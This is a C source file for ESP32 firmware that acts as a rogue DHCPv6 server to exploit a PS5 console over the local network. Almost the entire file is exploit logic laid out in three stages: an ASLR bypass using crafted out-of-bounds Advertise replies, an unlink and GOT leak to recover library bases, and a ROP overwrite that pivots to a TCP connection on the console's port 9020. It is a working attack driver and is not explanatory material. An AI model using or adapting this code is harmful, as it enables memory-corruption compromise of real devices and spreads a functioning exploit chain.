/* DHCPv6 server + exchange driver. Port of exploit.main's packet loop, using the
 * portable crafters in components/blupoint over lwIP sockets. Needs hardware. */
#include <string.h>
#include "net.h"
#include "bp_fw.h"
#include "bp_packets.h"
#include "esp_log.h"
#include "esp_timer.h"
#include "lwip/sockets.h"
#include "lwip/inet.h"

static const char *TAG = "dhcp6";
#define SRV_PORT 547
#define CLI_PORT 546

static int64_t now_ms(void) { return esp_timer_get_time() / 1000; }

static int make_socket(void) {
    int s = socket(AF_INET6, SOCK_DGRAM, 0);
    if (s < 0) return -1;
    int one = 1;
    setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in6 a = {0};
    a.sin6_family = AF_INET6;
    a.sin6_port = htons(SRV_PORT);
    if (bind(s, (struct sockaddr *)&a, sizeof(a)) < 0) { close(s); return -1; }
    /* Join ff02::1:2 (All_DHCP_Relay_Agents_and_Servers). */
    struct ipv6_mreq mreq = {0};
    inet_pton(AF_INET6, "ff02::1:2", &mreq.ipv6mr_multiaddr);
    mreq.ipv6mr_interface = 0;
    setsockopt(s, IPPROTO_IPV6, IPV6_ADD_MEMBERSHIP, &mreq, sizeof(mreq));
    return s;
}

/* Wait for one of up to 2 message types; resend RA every ra_ms. Returns len or -1. */
static int wait_msg(int s, const uint8_t *types, int ntypes, int timeout_ms,
                    int ra_ms, uint8_t *buf, size_t cap, struct sockaddr_in6 *from) {
    int64_t deadline = now_ms() + timeout_ms;
    int64_t next_ra = ra_ms > 0 ? now_ms() + ra_ms : 0;
    while (now_ms() < deadline) {
        if (next_ra && now_ms() >= next_ra) { ra_send(); next_ra = now_ms() + ra_ms; }
        struct timeval tv = {.tv_sec = 0, .tv_usec = 200000};
        setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
        socklen_t fl = sizeof(*from);
        int n = recvfrom(s, buf, cap, 0, (struct sockaddr *)from, &fl);
        if (n <= 0) continue;
        for (int i = 0; i < ntypes; i++)
            if ((uint8_t)buf[0] == types[i]) return n;
    }
    return -1;
}

static void send_pkt(int s, const uint8_t *p, size_t n, struct sockaddr_in6 *to) {
    to->sin6_port = htons(CLI_PORT);
    sendto(s, p, n, 0, (struct sockaddr *)to, sizeof(*to));
}

void run_exploit(const char *firmware) {
    bp_fw_t f;
    if (bp_fw_bind(&f, firmware) != 0) { ESP_LOGE(TAG, "no offsets for %s", firmware); return; }

    int s = make_socket();
    if (s < 0) { ESP_LOGE(TAG, "socket/bind failed"); return; }
    ra_send();
    ESP_LOGI(TAG, ">>> trigger 'Test Internet Connection' on the PS5 <<<");

    static uint8_t rx[4096];
    struct sockaddr_in6 from;
    uint8_t cid[256]; size_t cid_len = 0;
    uint8_t iaid[4], txid[3];
    uint64_t N = 0;
    const uint8_t SOL = BP_DHCP6_SOLICIT, REQ = BP_DHCP6_REQUEST;

    /* ── Exchange 1: ASLR bypass ── */
    for (int attempt = 0; attempt < 15 && !N; attempt++) {
        int n = wait_msg(s, &SOL, 1, attempt == 0 ? 30000 : 12000, 2000,
                         rx, sizeof(rx), &from);
        if (n < 4) { ra_send(); continue; }
        memcpy(txid, rx + 1, 3);
        const uint8_t *co; size_t col;
        if (bp_dhcp6_find_opt(rx, n, BP_OPT_CLIENTID, &co, &col) && col <= sizeof(cid)) {
            memcpy(cid, co, col); cid_len = col;
        }
        bp_extract_iaid(rx, n, iaid);

        bp_buf b; bp_buf_init(&b);
        bp_craft_oob_advertise(&b, txid, cid, cid_len, iaid);
        send_pkt(s, b.data, b.len, &from); bp_buf_free(&b);

        n = wait_msg(s, &REQ, 1, 5000, 0, rx, sizeof(rx), &from);
        if (n < 4) continue;
        uint8_t addr[16]; uint32_t pref, valid;
        if (!bp_extract_ia_addr(rx, n, addr, &pref, &valid)) continue;
        N = bp_derive_N(addr, pref, valid, f.sn);
        uint8_t rt[3]; memcpy(rt, rx + 1, 3);
        const uint8_t *rc; size_t rcl = 0; uint8_t rcid[256];
        if (bp_dhcp6_find_opt(rx, n, BP_OPT_CLIENTID, &rc, &rcl) && rcl <= sizeof(rcid))
            memcpy(rcid, rc, rcl);
        uint8_t riaid[4]; bp_extract_iaid(rx, n, riaid);
        bp_buf b2; bp_buf_init(&b2);
        bp_craft_short_reply(&b2, rt, rcid, rcl, riaid, 1);
        send_pkt(s, b2.data, b2.len, &from); bp_buf_free(&b2);
    }
    if (!N) { ESP_LOGE(TAG, "ASLR bypass failed"); close(s); return; }
    ESP_LOGI(TAG, "N = 0x%llx", (unsigned long long)N);

    /* ── Exchange 2: unlink + GOT leak ── */
    bp_gotleak_t info;
    int got = 0;
    for (int attempt = 0; attempt < 8 && !got; attempt++) {
        int n = wait_msg(s, &SOL, 1, attempt == 0 ? 15000 : 10000, 2000,
                         rx, sizeof(rx), &from);
        if (n < 4) { ra_send(); continue; }
        memcpy(txid, rx + 1, 3);
        const uint8_t *co; size_t col;
        if (bp_dhcp6_find_opt(rx, n, BP_OPT_CLIENTID, &co, &col) && col <= sizeof(cid)) {
            memcpy(cid, co, col); cid_len = col;
        }
        bp_extract_iaid(rx, n, iaid);
        bp_buf b; bp_buf_init(&b);
        bp_craft_got_leak_direct(&b, &f, N, txid, cid, cid_len, iaid, &info);
        send_pkt(s, b.data, b.len, &from); bp_buf_free(&b);
        got = 1;
    }
    if (!got) { ESP_LOGE(TAG, "exchange 2 failed"); close(s); return; }

    /* ── Wait for Request carrying GOT data ── */
    uint64_t LC = 0, LK = 0;
    int n = wait_msg(s, &REQ, 1, 5000, 0, rx, sizeof(rx), &from);
    if (n >= 4 && bp_extract_lc_lk(rx, n, &f, &LC, &LK)) {
        if (!bp_validate_base(LC) || !bp_validate_base(LK)) LC = LK = 0;
    }
    if (!LC) { ESP_LOGE(TAG, "GOT leak failed"); close(s); return; }
    ESP_LOGI(TAG, "LC=0x%llx LK=0x%llx", (unsigned long long)LC, (unsigned long long)LK);

    /* ── Exchange 3b: ROP overwrite → TCP pivot on PS5:9020 ── */
    uint8_t zt[3] = {0,0,0};
    bp_buf b; bp_buf_init(&b);
    bp_craft_rop_overwrite(&b, &f, N, LC, LK, 0, info.timer2_cb_off,
                           info.timer2_arg_off, zt, cid, cid_len, iaid, &info);
    send_pkt(s, b.data, b.len, &from); bp_buf_free(&b);
    close(s);

    ESP_LOGI(TAG, "ROP overwrite sent; connecting to TCP pivot...");
    tcp_pivot_accept_and_leak(firmware, N, LC, LK);
}
